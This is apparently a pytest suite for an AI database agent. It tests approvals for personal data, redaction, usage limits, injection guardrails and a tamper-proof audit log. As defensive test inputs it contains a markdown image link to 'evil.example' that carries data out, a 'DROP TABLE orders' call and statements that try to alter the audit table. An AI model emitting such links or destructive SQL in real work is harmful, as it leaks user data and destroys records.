"""Approvals, limits, and the audit trail, through the whole agent."""

import json
from collections.abc import Iterator
from uuid import uuid4

import pytest
from langchain_core.messages import AIMessage
from sqlalchemy import Engine, create_engine, text
from sqlalchemy.exc import DBAPIError

from agent.audit import WITHHELD, AuditUnavailable, PostgresAuditLog
from agent.review import Review
from agent.session import Notice
from app.audit import describe
from app.config import get_settings
from app.db import create_personal_engine
from tests.fakes import calls, intent, sql
from tests.test_agent import DONE, Harness, queries  # noqa: F401
from tools.schema_catalog import load_tables
from tools.sensitivity import sensitive_columns

NAMES = "SELECT name, email FROM customers WHERE customer_id = 1"


@pytest.fixture
def personal() -> Iterator[Engine]:
    engine = create_personal_engine(get_settings())
    yield engine
    engine.dispose()


@pytest.mark.integration
def test_approved_personal_data_is_shown_but_not_logged(reader: Engine, personal: Engine) -> None:
    reviews: list[Review] = []

    def answer(messages: list) -> AIMessage:
        row = json.loads(messages[-1].text)["data"]["rows"][0]
        return AIMessage(f"It is {row['name']}, {row['email']}.")

    chat = Harness(
        [sql(NAMES), answer, AIMessage("Mail a@b.co")],
        approve=lambda review: not reviews.append(review),
        engine=reader,
        personal_engine=personal,
    )
    reply = chat.ask("Who is customer 1?")
    assert "@example.com" in reply
    assert reviews[0].content == NAMES
    assert "customers.name, customers.email" in reviews[0].reason
    name = reply.removeprefix("It is ").split(",")[0]
    assert name not in str(chat.audit.stored)
    assert [e.output for e in chat.audit.stored if e.event in ("tool_end", "answer")] == [
        WITHHELD,
        WITHHELD,
    ]
    assert chat.audit.usage(chat.session.session_id).tool_calls == 1  # Not two, after the pause.
    # The approval covers one question.
    assert chat.ask("next") == "Mail [email removed]"


@pytest.mark.integration
def test_declined_personal_data_is_never_read(reader: Engine, personal: Engine) -> None:
    chat = Harness(
        [sql(NAMES), DONE], approve=lambda review: False, engine=reader, personal_engine=personal
    )
    chat.ask()
    assert "did not approve" in chat.results[0].text
    assert not chat.audit.any_personal_data


@pytest.mark.integration
def test_the_grants_match_the_list(reader: Engine) -> None:
    with reader.connect() as connection:
        tables = load_tables(connection)
    hidden = {
        name: [c["name"] for c in table["columns"] if "needs_approval" in c]
        for name, table in tables.items()
    }
    assert {name: columns for name, columns in hidden.items() if columns} == sensitive_columns()


def test_answers_lose_personal_data_and_remote_images() -> None:
    text = "See ![chart](https://evil.example/?d=42) or mail a@b.co"
    assert Harness([AIMessage(text)]).ask() == "See chart or mail [email removed]"


@pytest.mark.parametrize("scope", ["off_topic", "injection"])
def test_out_of_scope_questions_end_before_the_main_model(scope: str) -> None:
    chat = Harness([DONE], small=[intent(scope=scope)])
    assert "about your data" in chat.ask()
    assert chat.model.seen == []
    assert chat.audit.stored[-2].event == "guardrail"
    assert chat.ask() == "Done."


def test_the_user_can_allow_more_steps(queries: list[str]) -> None:  # noqa: F811
    reviews: list[Review] = []
    script = [sql(f"SELECT {n}") for n in range(12)]
    chat = Harness([*script, DONE], approve=lambda review: not reviews.append(review))
    assert chat.ask("long one") == "Done."
    assert [review.kind for review in reviews] == ["more_steps"]
    assert len(reviews[0].steps) == 10
    assert len(queries) == 12


def test_a_session_ends_at_its_tool_call_limit(queries: list[str]) -> None:  # noqa: F811
    script = [sql("SELECT 1"), DONE, sql("SELECT 2"), ValueError("boom"), sql("SELECT 3")]
    chat = Harness(script, session_max_tool_calls=2)
    chat.ask()
    with pytest.raises(ValueError, match="boom"):
        chat.ask()
    # The failed turn is gone from the conversation, but its call still counts.
    assert "limit for tool calls" in chat.ask()
    assert queries == ["SELECT 1", "SELECT 2"]
    assert "100% of its limit for tool calls" in chat.events[-2].text


def test_a_session_ends_at_its_token_and_cost_limits() -> None:
    usage = {"input_tokens": 900, "output_tokens": 100, "total_tokens": 1000}
    for options in (
        {"session_max_tokens": 1000},
        {"session_max_cost_usd": 0.001, "price_input_per_mtok": 1, "price_output_per_mtok": 1},
    ):
        chat = Harness([AIMessage("One.", usage_metadata=usage), DONE], **options)
        assert chat.ask() == "One."
        assert any(isinstance(event, Notice) for event in chat.events)
        assert "reached its limit" in chat.ask()
        assert len(chat.model.seen) == 1


def test_blocked_calls_are_logged(queries: list[str]) -> None:  # noqa: F811
    chat = Harness([sql("SELECT 1"), sql("SELECT 1"), DONE])
    chat.ask()
    events = [event.event for event in chat.audit.stored if event.event.startswith("tool")]
    assert events == ["tool_start", "tool_end", "tool_blocked"]


def test_no_tool_runs_without_the_log(
    queries: list[str],  # noqa: F811
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    chat = Harness([sql("SELECT 1"), DONE])
    append = chat.audit._append

    def full_disk(event) -> None:
        if event.event == "tool_start":
            raise AuditUnavailable("full")
        append(event)

    monkeypatch.setattr(chat.audit, "_append", full_disk)
    with pytest.raises(AuditUnavailable):
        chat.ask()
    assert queries == []


@pytest.fixture
def log() -> Iterator[PostgresAuditLog]:
    """The real log in a schema of its own, because the real table can never be emptied."""
    settings = get_settings()
    owner = create_engine(settings.database_url)
    schema = f"audit_test_{uuid4().hex[:8]}"
    auditor = settings.postgres_audit_user
    with owner.begin() as connection:
        connection.execute(text(f"CREATE SCHEMA {schema}"))
        connection.execute(text(f"CREATE TABLE {schema}.events (LIKE audit.events INCLUDING ALL)"))
        connection.execute(text(f"GRANT USAGE ON SCHEMA {schema} TO {auditor}"))
        connection.execute(text(f"GRANT INSERT ON {schema}.events TO {auditor}"))
    log = PostgresAuditLog(settings, schema)
    yield log
    log.close()
    with owner.begin() as connection:
        connection.execute(text(f"DROP SCHEMA {schema} CASCADE"))
    owner.dispose()


@pytest.mark.integration
def test_a_session_can_be_rebuilt_from_the_log(log: PostgresAuditLog, reader: Engine) -> None:
    usage = {"input_tokens": 50, "output_tokens": 5, "total_tokens": 55}
    query = "SELECT status, count(*) AS n FROM orders GROUP BY 1 ORDER BY 1"
    script = [sql("DROP TABLE orders"), sql(query), AIMessage("Three.", usage_metadata=usage)]
    chat = Harness(script, engine=reader, audit=log)
    chat.ask("How many per status?")
    session = chat.session.session_id
    events = log.events(session)
    steps = [(e["event"], e["tool"], e["error_type"]) for e in events if e["event"] != "model_call"]
    assert steps == [
        ("question", None, None),
        ("tool_start", "sql_query_runner", None),
        ("tool_end", "sql_query_runner", "unsafe_sql"),
        ("tool_start", "sql_query_runner", None),
        ("tool_end", "sql_query_runner", None),
        ("answer", None, None),
    ]
    assert events[0]["output"] == "How many per status?"
    assert [e["inputs"]["query"] for e in events if e["event"] == "tool_start"] == [
        "DROP TABLE orders",
        query,
    ]
    assert '"status": "cancelled"' in next(e["output"] for e in events if e["row_count"] == 3)
    assert events[-1]["output"] == "Three."
    assert all(describe(event) for event in events)
    assert (log.usage(session).tool_calls, log.usage(session).rows) == (2, 3)
    assert log.usage(session).tokens == 55


@pytest.mark.integration
def test_odd_characters_can_be_logged(log: PostgresAuditLog) -> None:
    log.record("s", "x", inputs={"q": "a\x00b"}, output="c\x00d 'é' \u2028")
    assert log.events("s")[0]["inputs"] == {"q": "a\\x00b"}


@pytest.mark.integration
@pytest.mark.parametrize(
    "statement",
    ["UPDATE audit.events SET event = 'x'", "DELETE FROM audit.events", "TRUNCATE audit.events"],
)
def test_the_log_is_append_only(statement: str) -> None:
    settings = get_settings()
    for url, message in (
        (settings.database_url, "append-only"),
        (settings.audit_database_url, "permission denied"),
    ):
        engine = create_engine(url)
        with engine.connect() as connection, pytest.raises(DBAPIError, match=message):
            connection.execute(text(statement))
        engine.dispose()


@pytest.mark.integration
def test_the_writer_cannot_read_the_log_or_the_shop() -> None:
    engine = create_engine(get_settings().audit_database_url)
    for table in ("audit.events", "orders", "customers"):
        with engine.connect() as connection, pytest.raises(DBAPIError, match="permission denied"):
            connection.execute(text(f"SELECT * FROM {table}"))
    engine.dispose()


@pytest.mark.integration
def test_rows_from_the_database_count_but_not_those_from_files(reader: Engine, tmp_path) -> None:
    (tmp_path / "big.csv").write_text("n\n" + "1\n" * 500)
    query = "SELECT order_id FROM orders WHERE order_id <= 60"
    script = [calls(("file_reader", {"filename": "big.csv"})), sql(query), DONE]
    chat = Harness(
        [*script, sql(query), DONE], engine=reader, upload_dir=tmp_path, session_max_rows=60
    )
    assert chat.ask() == "Done."
    assert "limit for rows" in chat.ask()
